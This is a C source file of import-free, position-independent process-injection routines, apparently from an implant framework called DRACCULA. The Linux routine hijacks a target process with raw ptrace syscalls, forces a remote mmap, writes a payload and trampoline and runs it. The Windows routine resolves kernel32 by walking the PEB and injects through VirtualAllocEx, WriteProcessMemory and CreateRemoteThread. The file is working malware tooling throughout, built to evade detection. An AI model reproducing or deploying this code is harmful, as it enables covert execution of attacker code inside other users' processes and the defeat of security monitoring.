/*
 * Freestanding process-injection helpers for the DRACCULA inject PIC module.
 * Linked into the inject module only (gc-sections/opt:ref drop these from
 * ordinary payloads). No libc or imported symbols are required.
 */
typedef unsigned char u8;
typedef unsigned short u16;
typedef unsigned int u32;
typedef unsigned long long u64;
typedef long long i64;

static int inject_err(u8 *out, u64 out_len, const char *msg, u64 len) {
    u64 n = len < out_len ? len : out_len;
    for (u64 i = 0; i < n; i++) {
        out[i] = (u8)msg[i];
    }
    return -(int)n;
}

#if defined(__linux__)

static long sc6(long n, long a1, long a2, long a3, long a4, long a5, long a6) {
    long ret;
    register long r10 __asm__("r10") = a4;
    register long r8 __asm__("r8") = a5;
    register long r9 __asm__("r9") = a6;
    __asm__ volatile(
        "syscall"
        : "=a"(ret)
        : "a"(n), "D"(a1), "S"(a2), "d"(a3), "r"(r10), "r"(r8), "r"(r9)
        : "rcx", "r11", "memory");
    return ret;
}

struct pic_regs {
    u64 r15, r14, r13, r12, rbp, rbx, r11, r10, r9, r8;
    u64 rax, rcx, rdx, rsi, rdi, orig_rax, rip, cs, eflags, rsp;
    u64 ss, fs_base, gs_base, ds, es, fs, gs;
};

static int wait_stop(int pid, int want_sig) {
    int status = 0;
    long r = sc6(61, pid, (long)&status, 0, 0, 0, 0);
    if (r != (long)pid) return 0;
    if ((status & 0xff) != 0x7f) return 0;
    if (want_sig >= 0 && ((status >> 8) & 0xff) != want_sig) return 0;
    return 1;
}

static int mem_read(int fd, u64 addr, u8 *buf, u64 len) {
    long r = sc6(17, fd, (long)buf, (long)len, (long)addr, 0, 0);
    return r == (long)len;
}

static int mem_write(int fd, u64 addr, const u8 *buf, u64 len) {
    long r = sc6(18, fd, (long)buf, (long)len, (long)addr, 0, 0);
    return r == (long)len;
}

static u64 build_proc_mem_path(char *path, u32 pid) {
    const char *prefix = "/proc/";
    u64 n = 0;
    for (u64 i = 0; prefix[i]; i++) path[n++] = prefix[i];
    char tmp[16];
    int tn = 0;
    u32 v = pid;
    if (v == 0) tmp[tn++] = '0';
    while (v > 0) {
        tmp[tn++] = (char)('0' + (v % 10));
        v /= 10;
    }
    while (tn > 0) path[n++] = tmp[--tn];
    path[n++] = '/';
    path[n++] = 'm';
    path[n++] = 'e';
    path[n++] = 'm';
    path[n] = 0;
    return n;
}

int pic_inject_linux(u32 pid, const u8 *payload, u64 payload_len, u8 *out, u64 out_len) {
    if (pid == 0 || payload_len == 0) {
        return inject_err(out, out_len, "inject failed: empty payload or pid\n", 38);
    }
    int pid_i = (int)pid;
    if (sc6(101, 16, pid_i, 0, 0, 0, 0) != 0) {
        return inject_err(out, out_len, "inject failed: ptrace attach denied\n", 36);
    }
    if (!wait_stop(pid_i, -1)) {
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: target did not stop\n", 36);
    }
    char path[64];
    build_proc_mem_path(path, pid);
    int fd = (int)sc6(2, (long)path, 2, 0, 0, 0, 0);
    if (fd < 0) {
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: cannot open /proc/pid/mem\n", 43);
    }
    struct pic_regs regs;
    if (sc6(101, 12, pid_i, 0, (long)&regs, 0, 0) != 0) {
        sc6(3, fd, 0, 0, 0, 0, 0);
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: ptrace getregs\n", 31);
    }
    struct pic_regs orig = regs;
    u64 saved_rip = regs.rip;
    u8 saved_code[3];
    if (!mem_read(fd, saved_rip, saved_code, 3)) {
        sc6(3, fd, 0, 0, 0, 0, 0);
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: cannot read target code\n", 40);
    }
    u8 patch[3] = {0x0f, 0x05, 0xcc};
    if (!mem_write(fd, saved_rip, patch, 3)) {
        sc6(3, fd, 0, 0, 0, 0, 0);
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: cannot patch target code\n", 41);
    }
    u64 code_region = ((payload_len + 22 + 4095) / 4096) * 4096;
    u64 total = code_region + 65536 + 8192;
    struct pic_regs call_regs = regs;
    call_regs.rax = 9;
    call_regs.orig_rax = 0xffffffffffffffffULL;
    call_regs.rdi = 0;
    call_regs.rsi = total;
    call_regs.rdx = 7;
    call_regs.r10 = 0x22;
    call_regs.r8 = 0xffffffffffffffffULL;
    call_regs.r9 = 0;
    if (sc6(101, 13, pid_i, 0, (long)&call_regs, 0, 0) != 0 ||
        sc6(101, 7, pid_i, 0, 0, 0, 0) != 0 ||
        !wait_stop(pid_i, 5)) {
        mem_write(fd, saved_rip, saved_code, 3);
        sc6(101, 13, pid_i, 0, (long)&regs, 0, 0);
        sc6(3, fd, 0, 0, 0, 0, 0);
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: remote mmap failed\n", 34);
    }
    struct pic_regs after = orig;
    sc6(101, 12, pid_i, 0, (long)&after, 0, 0);
    u64 mem = after.rax;
    mem_write(fd, saved_rip, saved_code, 3);
    sc6(101, 13, pid_i, 0, (long)&regs, 0, 0);
    if (mem == 0 || mem > 0x00007fffffffffffULL) {
        sc6(3, fd, 0, 0, 0, 0, 0);
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: remote mmap returned error\n", 42);
    }
    u64 outmem = mem + code_region;
    u8 tramp[33];
    u64 ti = 0;
    tramp[ti++] = 0x48; tramp[ti++] = 0xbf;
    for (int i = 0; i < 8; i++) tramp[ti++] = (u8)((outmem >> (i * 8)) & 0xff);
    tramp[ti++] = 0x48; tramp[ti++] = 0xbe;
    for (int i = 0; i < 8; i++) tramp[ti++] = (u8)(((u64)65536 >> (i * 8)) & 0xff);
    tramp[ti++] = 0x48; tramp[ti++] = 0xb8;
    for (int i = 0; i < 8; i++) tramp[ti++] = (u8)((mem >> (i * 8)) & 0xff);
    tramp[ti++] = 0xff; tramp[ti++] = 0xd0; tramp[ti++] = 0xcc;
    if (!mem_write(fd, mem, payload, payload_len) ||
        !mem_write(fd, mem + payload_len, tramp, 33)) {
        sc6(3, fd, 0, 0, 0, 0, 0);
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: cannot write remote payload\n", 42);
    }
    struct pic_regs exec_regs = regs;
    exec_regs.rip = mem + payload_len;
    exec_regs.rax = 0;
    exec_regs.orig_rax = 0xffffffffffffffffULL;
    exec_regs.rsp = mem + total - 16;
    if (sc6(101, 13, pid_i, 0, (long)&exec_regs, 0, 0) != 0 ||
        sc6(101, 7, pid_i, 0, 0, 0, 0) != 0 ||
        !wait_stop(pid_i, 5)) {
        sc6(101, 13, pid_i, 0, (long)&regs, 0, 0);
        sc6(3, fd, 0, 0, 0, 0, 0);
        sc6(101, 17, pid_i, 0, 0, 0, 0);
        return inject_err(out, out_len, "inject failed: remote payload failed\n", 36);
    }
    struct pic_regs done = orig;
    sc6(101, 12, pid_i, 0, (long)&done, 0, 0);
    u64 ret_len = done.rax;
    sc6(101, 13, pid_i, 0, (long)&regs, 0, 0);
    int result;
    if (ret_len > out_len || ret_len > 65536) {
        result = inject_err(out, out_len, "inject failed: invalid output length\n", 37);
    } else if (!mem_read(fd, outmem, out, ret_len)) {
        result = inject_err(out, out_len, "inject failed: cannot read remote output\n", 41);
    } else {
        result = (int)ret_len;
    }
    sc6(3, fd, 0, 0, 0, 0, 0);
    sc6(101, 17, pid_i, 0, 0, 0, 0);
    return result;
}

#endif

#if defined(_WIN32)

static u64 read_gs_qword(u64 off) {
    u64 v;
    __asm__ volatile("movq %%gs:(%1), %0" : "=r"(v) : "r"(off));
    return v;
}

static int ascii_eq_ci(const char *a, const char *b) {
    while (*a && *b) {
        char ca = *a;
        char cb = *b;
        if (ca >= 'A' && ca <= 'Z') ca = (char)(ca + 32);
        if (cb >= 'A' && cb <= 'Z') cb = (char)(cb + 32);
        if (ca != cb) return 0;
        a++;
        b++;
    }
    return *a == 0 && *b == 0;
}

static int utf16_eq_ci(const u16 *a, u32 chars, const char *b) {
    for (u32 i = 0; i < chars; i++) {
        u16 ca = a[i];
        char cb = b[i];
        if (cb == 0) return 0;
        if (ca >= 'A' && ca <= 'Z') ca = (u16)(ca + 32);
        if (cb >= 'A' && cb <= 'Z') cb = (char)(cb + 32);
        if (ca != (u16)(unsigned char)cb) return 0;
    }
    return b[chars] == 0;
}

static u8 *win_kernel32(void) {
    u8 *peb = (u8 *)read_gs_qword(0x60);
    u8 *ldr = *(u8 **)(peb + 0x18);
    u8 *head = ldr + 0x20;
    u8 *cur = *(u8 **)head;
    while (cur != head) {
        u8 *entry = cur - 0x10;
        u16 len = *(u16 *)(entry + 0x58);
        u16 *buf = *(u16 **)(entry + 0x60);
        if (len >= 12 && utf16_eq_ci(buf, 12, "kernel32.dll")) {
            return *(u8 **)(entry + 0x30);
        }
        cur = *(u8 **)cur;
    }
    return 0;
}

static u64 win_resolve(u8 *base, const char *name) {
    if (!base) return 0;
    u32 pe_off = *(u32 *)(base + 0x3c);
    u8 *nt = base + pe_off;
    u16 magic = *(u16 *)(nt + 24);
    if (magic != 0x20b) return 0;
    u32 exp_rva = *(u32 *)(nt + 24 + 0x70);
    if (exp_rva == 0) return 0;
    u8 *exp = base + exp_rva;
    u32 num_names = *(u32 *)(exp + 0x18);
    u32 funcs = *(u32 *)(exp + 0x1c);
    u32 names = *(u32 *)(exp + 0x20);
    u32 ords = *(u32 *)(exp + 0x24);
    for (u32 i = 0; i < num_names; i++) {
        u32 name_rva = *(u32 *)(base + names + i * 4);
        const char *fn = (const char *)(base + name_rva);
        if (ascii_eq_ci(fn, name)) {
            u16 ord = *(u16 *)(base + ords + i * 2);
            u32 fn_rva = *(u32 *)(base + funcs + ord * 4);
            return (u64)(base + fn_rva);
        }
    }
    return 0;
}

typedef u64 (__stdcall *fn1)(u64);
typedef u64 (__stdcall *fn2)(u64, u64);
typedef u64 (__stdcall *fn3)(u64, u64, u64);
typedef u64 (__stdcall *fn4)(u64, u64, u64, u64);
typedef u64 (__stdcall *fn5)(u64, u64, u64, u64, u64);
typedef u64 (__stdcall *fn7)(u64, u64, u64, u64, u64, u64, u64);

int pic_inject_windows(u32 pid, const u8 *payload, u64 payload_len, u8 *out, u64 out_len) {
    if (pid == 0 || payload_len == 0) {
        return inject_err(out, out_len, "inject failed: empty payload or pid\n", 38);
    }
    u8 *k32 = win_kernel32();
    u64 p_open = win_resolve(k32, "OpenProcess");
    u64 p_close = win_resolve(k32, "CloseHandle");
    u64 p_alloc = win_resolve(k32, "VirtualAllocEx");
    u64 p_free = win_resolve(k32, "VirtualFreeEx");
    u64 p_write = win_resolve(k32, "WriteProcessMemory");
    u64 p_read = win_resolve(k32, "ReadProcessMemory");
    u64 p_protect = win_resolve(k32, "VirtualProtectEx");
    u64 p_thread = win_resolve(k32, "CreateRemoteThread");
    u64 p_wait = win_resolve(k32, "WaitForSingleObject");
    u64 p_exit = win_resolve(k32, "GetExitCodeThread");
    if (!p_open || !p_close || !p_alloc || !p_free || !p_write || !p_read ||
        !p_protect || !p_thread || !p_wait || !p_exit) {
        return inject_err(out, out_len, "inject failed: kernel32 resolve failed\n", 40);
    }
    u64 process = ((fn3)p_open)(0x1f0fff, 0, pid);
    if (!process) {
        return inject_err(out, out_len, "inject failed: OpenProcess failed\n", 34);
    }
    u64 code_len = ((payload_len + 22 + 4095) / 4096) * 4096;
    u64 remote = ((fn5)p_alloc)(process, 0, code_len, 0x3000, 0x04);
    if (!remote) {
        ((fn1)p_close)(process);
        return inject_err(out, out_len, "inject failed: VirtualAllocEx code failed\n", 41);
    }
    u64 outmem = ((fn5)p_alloc)(process, 0, 65536, 0x3000, 0x04);
    if (!outmem) {
        ((fn4)p_free)(process, remote, 0, 0x8000);
        ((fn1)p_close)(process);
        return inject_err(out, out_len, "inject failed: VirtualAllocEx output failed\n", 43);
    }
    u64 written = 0;
    if (!((fn5)p_write)(process, remote, (u64)payload, payload_len, (u64)&written) || written != payload_len) {
        ((fn4)p_free)(process, outmem, 0, 0x8000);
        ((fn4)p_free)(process, remote, 0, 0x8000);
        ((fn1)p_close)(process);
        return inject_err(out, out_len, "inject failed: WriteProcessMemory payload failed\n", 47);
    }
    u8 stub[22];
    u64 si = 0;
    stub[si++] = 0x48; stub[si++] = 0xba;
    for (int i = 0; i < 8; i++) stub[si++] = (u8)(((u64)65536 >> (i * 8)) & 0xff);
    stub[si++] = 0x48; stub[si++] = 0xb8;
    for (int i = 0; i < 8; i++) stub[si++] = (u8)((remote >> (i * 8)) & 0xff);
    stub[si++] = 0xff; stub[si++] = 0xe0;
    u64 swritten = 0;
    if (!((fn5)p_write)(process, remote + payload_len, (u64)stub, 22, (u64)&swritten)) {
        ((fn4)p_free)(process, outmem, 0, 0x8000);
        ((fn4)p_free)(process, remote, 0, 0x8000);
        ((fn1)p_close)(process);
        return inject_err(out, out_len, "inject failed: WriteProcessMemory stub failed\n", 44);
    }
    u32 old_prot = 0;
    if (!((fn5)p_protect)(process, remote, code_len, 0x20, (u64)&old_prot)) {
        ((fn4)p_free)(process, outmem, 0, 0x8000);
        ((fn4)p_free)(process, remote, 0, 0x8000);
        ((fn1)p_close)(process);
        return inject_err(out, out_len, "inject failed: VirtualProtectEx failed\n", 39);
    }
    u32 tid = 0;
    u64 thread = ((fn7)p_thread)(process, 0, 0, remote + payload_len, outmem, 0, (u64)&tid);
    if (!thread) {
        ((fn4)p_free)(process, outmem, 0, 0x8000);
        ((fn4)p_free)(process, remote, 0, 0x8000);
        ((fn1)p_close)(process);
        return inject_err(out, out_len, "inject failed: CreateRemoteThread failed\n", 41);
    }
    u64 wait = ((fn2)p_wait)(thread, 30000);
    u32 code = 0;
    ((fn2)p_exit)(thread, (u64)&code);
    int result;
    if (wait != 0 || (u64)code > out_len || (u64)code > 65536) {
        result = inject_err(out, out_len, "inject failed: remote thread failed\n", 36);
    } else {
        u32 got = 0;
        if (!((fn5)p_read)(process, outmem, (u64)out, (u64)code, (u64)&got) || (u64)got > (u64)code) {
            result = inject_err(out, out_len, "inject failed: ReadProcessMemory failed\n", 39);
        } else {
            result = (int)got;
        }
    }
    ((fn1)p_close)(thread);
    ((fn4)p_free)(process, outmem, 0, 0x8000);
    ((fn4)p_free)(process, remote, 0, 0x8000);
    ((fn1)p_close)(process);
    return result;
}

#endif
